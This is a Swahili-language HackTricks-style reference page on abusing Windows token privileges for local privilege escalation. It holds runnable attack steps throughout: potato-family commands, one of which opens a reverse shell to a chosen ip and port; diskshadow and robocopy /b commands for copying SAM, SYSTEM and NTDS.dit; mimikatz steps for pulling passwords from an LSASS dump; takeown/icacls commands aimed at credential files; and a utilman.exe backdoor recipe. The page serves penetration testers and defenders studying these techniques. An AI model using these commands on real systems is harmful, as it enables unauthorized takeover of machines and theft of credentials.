# <span class="translation-source-anchor" id="abusing-tokens"></span>Matumizi Mabaya ya Tokeni

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Tokeni

Ikiwa **hujui Tokeni za Ufikiaji za Windows ni nini** , soma ukurasa huu kabla ya kuendelea:


{{#ref}}
access-tokens.md
{{#endref}}

**Unaweza kuongeza marupurupu kwa kutumia vibaya tokeni ambazo tayari unazo.**

### SeImpersonatePrivilege

Ruhusa hii huwezesha mchakato kujifanya kuwa tokeni nyingine (lakini si kuunda tokeni) unapoweza kupata kishikio cha tokeni hiyo. Tokeni yenye marupurupu inaweza kupatikana kutoka kwa huduma ya Windows (DCOM) kwa kuishawishi itekeleze uthibitishaji wa NTLM dhidi ya unyonyaji, na hivyo kuwezesha utekelezaji wa mchakato wenye marupurupu ya SYSTEM.<sup>[[2]](#references)</sup> Mbinu hii inaweza kutumiwa vibaya kwa kutumia zana kama vile [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (ambayo inahitaji WinRM izimwe), [SweetPotato](https://github.com/CCob/SweetPotato), na [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Programu ya wavuti inayopatikana kupitia loopback pekee inaweza kuwa kidokezo tofauti cha kulazimisha uthibitishaji ikiwa mtumiaji wa ndani anaweza kufikia endpoint iliyothibitishwa inayotuma ombi kwa URL iliyochaguliwa na mpigaji, kwa kutumia utambulisho wenye marupurupu zaidi. Kagua uidhinishaji wa endpoint na vizuizi vya URL, utambulisho halisi wa mteja anayetuma ombi na tabia yake ya uthibitishaji, na ikiwa mteja huyo anaweza kufikia kisikilizaji kinachodhibitiwa na mtumiaji mwenye marupurupu ya chini. Kuwashwa kwa `SeImpersonatePrivilege`, kisikilizaji cha IIS, au kigezo cha kuleta URL pekee hakuthibitishi kuwepo kwa tokeni yenye marupurupu au njia ya kuongeza marupurupu. Fanya ukaguzi huu bila kuingilia; usitume maombi ya kulazimisha uthibitishaji wakati wa kuorodhesha. Tazama nyaraka za Microsoft kuhusu [kujifanya kuwa mteja](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) na [utambulisho wa kundi la programu la IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Vidokezo vya kisasa kwa waendeshaji:

- **JuicyPotato ni ya zamani**: kwenye Windows 10 1809+/Server 2019+, pendelea **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, au **PrintSpoofer** , kutegemea ni kiolesura gani cha RPC/COM bado kinaweza kufikiwa.
- Ikiwa ulivamia huduma inayoendeshwa kama **`LOCAL SERVICE`** au **`NETWORK SERVICE`** na `whoami /priv` inaonyesha **tokeni iliyochujwa** bila `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, rejesha kwanza **seti chaguomsingi ya marupurupu** ya akaunti (kwa mfano kwa kutumia **FullPowers**) kisha ujaribu tena familia ya potato.<sup>[[3]](#references)</sup>
- Baadhi ya matawi mapya zaidi ni rahisi zaidi kutumia kwa waendeshaji kuliko zana za awali. Kwa mfano, **SigmaPotato** huongeza utekelezaji wa ndani ya kumbukumbu na uoanifu na Windows za kisasa, huku **PrintNotifyPotato** ikitumia vibaya huduma ya COM ya PrintNotify na mara nyingi ikiwa na manufaa wakati njia ya kawaida ya Spooler imezimwa.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Inafanana sana na **SeImpersonatePrivilege**; itatumia **mbinu ileile** kupata tokeni yenye marupurupu.\
Kisha, ruhusa hii huwezesha **kukabidhi tokeni ya msingi** kwa mchakato mpya/uliosimamishwa. Ukiwa na tokeni ya kuiga yenye marupurupu, unaweza kutoa tokeni ya msingi (DuplicateTokenEx).\
Ukiwa na tokeni, unaweza kuunda **mchakato mpya** kwa kutumia 'CreateProcessAsUser' au kuunda mchakato uliosimamishwa na **kuweka tokeni** (kwa ujumla, huwezi kurekebisha tokeni msingi ya mchakato unaoendelea).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Ukiwasha tokeni hii, unaweza kutumia **KERB_S4U_LOGON** kupata **tokeni ya uigaji** ya mtumiaji mwingine yeyote bila kujua vitambulisho vyake, **kuongeza kikundi chochote** (wasimamizi) kwenye tokeni, kuweka **kiwango cha uadilifu** cha tokeni kuwa "**wastani**", na kukabidhi tokeni hii kwa **thread ya sasa** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Kwa kutumia ruhusa hii, mfumo husababisha **ruhusa zote za kusoma kutolewa** kwa faili yoyote (zinazohusu shughuli za kusoma pekee). Hutumika **kusoma heshi za nywila za akaunti za Msimamizi wa ndani** kutoka kwenye sajili, kisha zana kama vile "**psexec**" au "**wmiexec**" zinaweza kutumiwa pamoja na heshi hiyo (mbinu ya Pass-the-Hash). Hata hivyo, mbinu hii hushindwa katika hali mbili: akaunti ya Msimamizi wa Ndani ikiwa imezimwa, au ikiwa kuna sera inayoondoa haki za usimamizi kwa Wasimamizi wa Ndani wanaounganisha kwa mbali.<sup>[[2]](#references)</sup>\
Kwa vitendo, utaratibu wa ndani unaotegemewa zaidi kwa kawaida ni **VSS + `robocopy /b`**: tengeneza/onyesha nakala ya kivuli, kisha nakili `SAM`/`SYSTEM` au `NTDS.dit` katika **hali ya kuhifadhi nakala**, ambayo hukwepa ACL za faili.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Unaweza **kutumia vibaya ruhusa hii** kwa:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- kumfuata **IppSec** katika [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Au kama ilivyoelezwa katika sehemu ya **kuongeza marupurupu kwa kutumia Backup Operators** ya:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Ruhusa hii hutoa **ufikiaji wa kuandika** kwenye faili yoyote ya mfumo, bila kujali Orodha ya Udhibiti wa Ufikiaji (ACL) ya faili hiyo. Hufungua uwezekano mwingi wa kuongeza marupurupu, ikiwemo uwezo wa **kurekebisha huduma**, kutekeleza utekaji wa DLL, na kuweka **vitatuzi** kupitia Chaguo za Utekelezaji wa Faili za Picha, pamoja na mbinu nyingine nyingi.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege ni ruhusa yenye nguvu, inayofaa hasa mtumiaji anapoweza kuiga tokeni, lakini pia inafaa hata bila SeImpersonatePrivilege. Uwezo huu hutegemea uwezo wa kuiga tokeni inayowakilisha mtumiaji yuleyule na ambayo kiwango chake cha uadilifu hakizidi kile cha mchakato wa sasa.<sup>[[2]](#references)</sup>

**Mambo Muhimu:**

- **Kuiga bila SeImpersonatePrivilege:** Inawezekana kutumia SeCreateTokenPrivilege kupata EoP kwa kuiga tokeni katika hali mahususi.
- **Masharti ya kuiga tokeni:** Ili uigaji ufanikiwe, tokeni lengwa lazima iwe ya mtumiaji yuleyule na iwe na kiwango cha uadilifu kilicho sawa au cha chini kuliko kiwango cha uadilifu cha mchakato unaojaribu kuiiga.
- **Kuunda na kurekebisha tokeni za uigaji:** Watumiaji wanaweza kuunda tokeni ya uigaji na kuiboresha kwa kuongeza SID (Kitambulisho cha Usalama) cha kikundi chenye marupurupu.

### SeLoadDriverPrivilege

Ruhusa hii huwezesha mchakato **kupakia na kupakua viendeshi vya vifaa** kwa kuunda ingizo la sajili lenye thamani mahususi za `ImagePath` na `Type`. Kwa kuwa ufikiaji wa moja kwa moja wa kuandika kwenye `HKLM` (HKEY_LOCAL_MACHINE) umezuiwa, `HKCU` (HKEY_CURRENT_USER) inaweza kutumika badala yake. Hata hivyo, njia mahususi inahitajika ili ingizo la `HKCU` litambuliwe na kernel kama usanidi wa kiendeshi.<sup>[[2]](#references)</sup>

Matumizi ya kisasa ya kiudhalilishaji kwa kawaida ni **BYOVD** (leta kiendeshi chako chenye udhaifu): pakia kiendeshi cha kernel **kilichotiwa saini lakini chenye udhaifu** , kisha utumie IOCTL zake kuzima ulinzi au kuruka hadi utekelezaji wa msimbo wa kernel. Kumbuka kwamba katika matoleo ya hivi karibuni ya Windows 11/Server, **orodha ya Microsoft ya kuzuia viendeshi vyenye udhaifu** na/au **HVCI/Memory Integrity** mara nyingi huvuruga minyororo ya zamani iliyochapishwa hadharani; kwa hiyo mifano ya kawaida ya aina ya `szkg64.sys` si ya kutegemewa tena katika hali zote.

Njia hii ni `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, ambapo `<RID>` ni Kitambulishi Jamaa (Relative Identifier) cha mtumiaji wa sasa. Ndani ya `HKCU`, njia hii yote lazima iundwe na thamani mbili ziwekwe:<sup>[[2]](#references)</sup>

- `ImagePath`, ambayo ni njia ya faili jozi itakayotekelezwa
- `Type`, yenye thamani ya `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Hatua za kufuata:**

1. Fikia `HKCU` badala ya `HKLM` kwa sababu ufikiaji wa kuandika umezuiwa.
2. Unda njia `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` ndani ya `HKCU`, ambapo `<RID>` inawakilisha Kitambulishi Jamaa cha mtumiaji wa sasa.
3. Weka `ImagePath` iwe njia ya utekelezaji ya faili jozi.
4. Weka `Type` kuwa `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Njia zaidi za kutumia vibaya ruhusa hii katika [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Hii inafanana na **SeRestorePrivilege**. Kazi yake kuu huruhusu mchakato **kumiliki kitu**, na hivyo kukwepa sharti la kuwa na ufikiaji wa hiari ulioidhinishwa waziwazi kwa kutoa haki za ufikiaji za WRITE_OWNER. Mchakato huu huhusisha kwanza kupata umiliki wa ufunguo wa sajili unaolengwa ili kuweza kuuandika, kisha kubadilisha DACL ili kuruhusu shughuli za uandishi.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Ruhusa hii huruhusu **utatuzi wa hitilafu katika michakato mingine**, ikiwemo kusoma na kuandika kwenye kumbukumbu yake. Kwa kutumia ruhusa hii, mbinu mbalimbali za kuingiza msimbo kwenye kumbukumbu, zinazoweza kukwepa suluhu nyingi za kingavirusi na za kuzuia uvamizi kwenye seva pangishi, zinaweza kutumika.<sup>[[2]](#references)</sup>

Katika Windows za kisasa, kumbuka kwamba `SeDebugPrivilege` kwa kawaida inatosha kufungua **michakato ya SYSTEM isiyolindwa** na kunakili tokeni zake, lakini **haimaanishi** kwamba unaweza kufikia **LSASS**. Ikiwa **RunAsPPL / LSA Protection** imewashwa, michakato isiyolindwa haiwezi kusoma kutoka au kuingiza msimbo kwenye LSASS hata kama `SeDebugPrivilege` ipo. Katika hali hiyo, iba tokeni kutoka kwa mchakato mwingine wa SYSTEM usio wa PPL, au unganisha na njia ya kukwepa PPL/BYOVD badala ya kudhani kwamba `procdump` itafanya kazi. Kwa mfano kamili wa kunakili tokeni kwa kutumia `SeDebugPrivilege` + `SeImpersonatePrivilege`, angalia [ukurasa huu](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Dum pu kumbukumbu

Unaweza kutumia [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) kutoka kwenye [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) ili **kunasa kumbukumbu ya mchakato**. Hasa, hili linaweza kutumika kwa mchakato wa **Huduma ya Mfumo Mdogo wa Mamlaka ya Usalama wa Ndani (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)), ambao unawajibika kuhifadhi vitambulisho vya mtumiaji mara tu mtumiaji anapofaulu kuingia kwenye mfumo.

Kisha unaweza kupakia faili hii ya dump katika mimikatz ili kupata nywila:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Huenda faili ya dump ya LSASS iliyohifadhiwa awali na inayosomeka ikapatikana hata kama akaunti ya sasa haina ruhusa ya kunasa mchakato unaolindwa unaoendelea. Chukulia faili ya dump au hifadhi yenye jina linalofanana kama kidokezo tu: thibitisha ufikiaji na yaliyomo, kisha tathmini kama kitambulisho chochote kilichopatikana bado ni halali na kinatoa muktadha wenye mapendeleo ya juu zaidi. Majina ya faili pekee hayathibitishi kwamba hifadhi ina faili ya dump au kwamba vitambulisho vinaweza kutumika tena.

#### <span class="translation-source-anchor" id="rce"></span>Utekelezaji wa msimbo wa mbali (RCE)

Ikiwa unataka kupata ganda la `NT SYSTEM`, unaweza kutumia:

- [**SeDebugPrivilege-Exploit (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (Hati ya PowerShell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Haki hii (Kutekeleza kazi za matengenezo ya volume) inaweza kusaidia shughuli za volume zenye mapendeleo ya juu, lakini yenyewe haihakikishi ufikiaji wa kishikio cha raw-volume kinachosomeka au ufikiaji wa faili kiholela. ACL za kifaa, hali ya tokeni, toleo la Windows na operesheni iliyoombwa bado ni muhimu. Operesheni ya udhibiti wa volume inayoruhusiwa inaweza badala yake kubadilisha ACL za mfumo wa faili; hilo ni tendo linalobadilisha hali na linaweza kuathiri volume nzima. Kwenye seva pangishi ya CA, matumizi mabaya ya cheti pia yanahitaji ufikiaji wa nyenzo za ufunguo binafsi zinazoweza kutumika, na faili zinazolindwa na EFS bado zinahitaji ufunguo ulioidhinishwa wa kusimbua au kurejesha. Tazama masharti ya kina hapa chini.<sup>[[5]](#references)</sup>

Tazama mbinu za kina na hatua za kupunguza hatari:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Angalia mapendeleo

```
whoami /priv
```

**Tokeni zinazoonekana kama Zimezimwa** kwa kawaida zinaweza kuwashwa, kwa hiyo mara nyingi unaweza kutumia vibaya mapendeleo ya _Yamewashwa_ na _Yamezimwa_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Washa tokeni zote

Ikiwa una mapendeleo yaliyolemazwa, unaweza kutumia hati [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) kuwasha tokeni zote:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Au **hati** iliyopachikwa kwenye [**chapisho**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) hili.

## <span class="translation-source-anchor" id="table"></span>Jedwali

Jedwali kamili la tokeni za haki katika [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin), muhtasari ulio hapa chini utaorodhesha tu njia za moja kwa moja za kutumia haki hiyo kupata kipindi cha msimamizi au kusoma faili nyeti.<sup>[[1]](#references)</sup>

| Haki                  | Athari      | Zana                    | Njia ya utekelezaji                                                                                                                                                                                                                                                                                                                                     | Maelezo                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Msimamizi**_ | Zana ya wahusika wengine          | _"Ingemwezesha mtumiaji kujifanya kuwa wamiliki wa tokeni na kupata haki za juu hadi kiwango cha mfumo wa NT akitumia zana kama potato.exe, rottenpotato.exe na juicypotato.exe"_                                                                                                                                                                                                      | Asante [Aurélien Chalot](https://twitter.com/Defte_) kwa sasisho. Nitajaribu kulieleza upya kwa mtindo unaofanana zaidi na mapishi hivi karibuni.                                                                                                                                                                                         |
| **`SeBackup`**             | **Tishio**  | _**Amri zilizojengewa ndani**_ | Soma faili nyeti kwa kutumia `robocopy /b` au visaidizi maalum vya kunakili vinavyotambua SeBackup.                                                                                                                                                                                                                                                                 | <p>- Inafaa sana kwa `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit`, na wakati mwingine `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` ni rahisi kutumia, lakini cmdlet/API maalum za SeBackup mara nyingi zina uwezo zaidi wa kushughulikia faili zilizofungwa au zilizo wazi.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Msimamizi**_ | Zana ya wahusika wengine          | Unda tokeni yoyote, ikijumuisha haki za msimamizi wa ndani, ukitumia `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Msimamizi**_ | **PowerShell**          | Nakili tokeni ya SYSTEM ambayo si **PPL** au tupa kumbukumbu kutoka kwa mchakato ambao haujalindwa.                                                                                                                                                                                                                                                                 | <p>Kutupa kumbukumbu ya LSASS kwa kawaida huzuiwa ikiwa RunAsPPL/LSA Protection imewashwa.</p><p>Hati inapatikana kwenye [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Msimamizi**_ | Zana ya wahusika wengine          | Tumia **familia ya Potato** / uigaji wa mtumiaji kupitia bomba lenye jina ili kuzindua SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato`, n.k.).                                                                                                                                                                                    | <p>Inafaa zaidi katika akaunti za huduma kama IIS APPPOOL, MSSQL, kazi zilizopangwa, au muktadha wowote ambao tayari una `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Msimamizi**_ | Zana ya wahusika wengine          | <p>1. Pakia kiendeshi cha kernel kilichotiwa saini lakini chenye udhaifu (BYOVD)<br>2. Tumia IOCTL za kiendeshi kupata uwezo wa kusoma/kuandika kernel, kuzima zana za usalama, au kupata mamlaka ya SYSTEM<br><br>Vinginevyo, ruhusa hii inaweza kutumika kupakua viendeshi vinavyohusiana na usalama kwa amri iliyojengewa ndani ya `fltMC`, yaani `fltMC sysmondrv`</p>                     | <p>Viendeshi vya zamani vya umma kama `szkg64.sys` vinazuiwa zaidi kwenye Windows za kisasa na orodha ya viendeshi vyenye udhaifu / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Msimamizi**_ | **PowerShell**          | <p>1. Fungua PowerShell/ISE huku ruhusa ya SeRestore ikiwa ipo.<br>2. Washa ruhusa hiyo kwa kutumia <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Badilisha jina la utilman.exe liwe utilman.old<br>4. Badilisha jina la cmd.exe liwe utilman.exe<br>5. Funga skrini na ubonyeze Win+U</p> | <p>Baadhi ya programu za AV zinaweza kutambua shambulio hili.</p><p>Mbinu mbadala hutegemea kubadilisha faili za programu za huduma zilizohifadhiwa kwenye "Program Files" kwa kutumia ruhusa hiyo hiyo</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Msimamizi**_ | _**Amri zilizojengewa ndani**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Badilisha jina la cmd.exe liwe utilman.exe<br>4. Funga skrini na ubonyeze Win+U</p>                                                                                                                                       | <p>Baadhi ya programu za AV zinaweza kutambua shambulio hili.</p><p>Mbinu mbadala hutegemea kubadilisha faili za programu za huduma zilizohifadhiwa kwenye "Program Files" kwa kutumia ruhusa hiyo hiyo.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Msimamizi**_ | Zana ya wahusika wengine          | <p>Dhibiti tokeni ili zijumuishe haki za msimamizi wa ndani. Huenda ikahitaji SeImpersonate.</p><p>Inahitaji kuthibitishwa.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [gtworek/Priv2Admin - njia za kutumia vibaya ruhusa za Windows ili kupata haki za msimamizi](https://github.com/gtworek/Priv2Admin)
- [2] [Kutumia Vibaya Haki za Tokeni kwa LPE](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Nirudishieni Haki Zangu! Tafadhali?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (hali ya chelezo ya `/b` hukwepa ukaguzi wa ACL wa faili/folda)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Tekeleza kazi za matengenezo ya ujazo (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Cheti (SeManageVolumePrivilege → utoaji wa siri wa ufunguo wa CA → Cheti Dhahabu)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
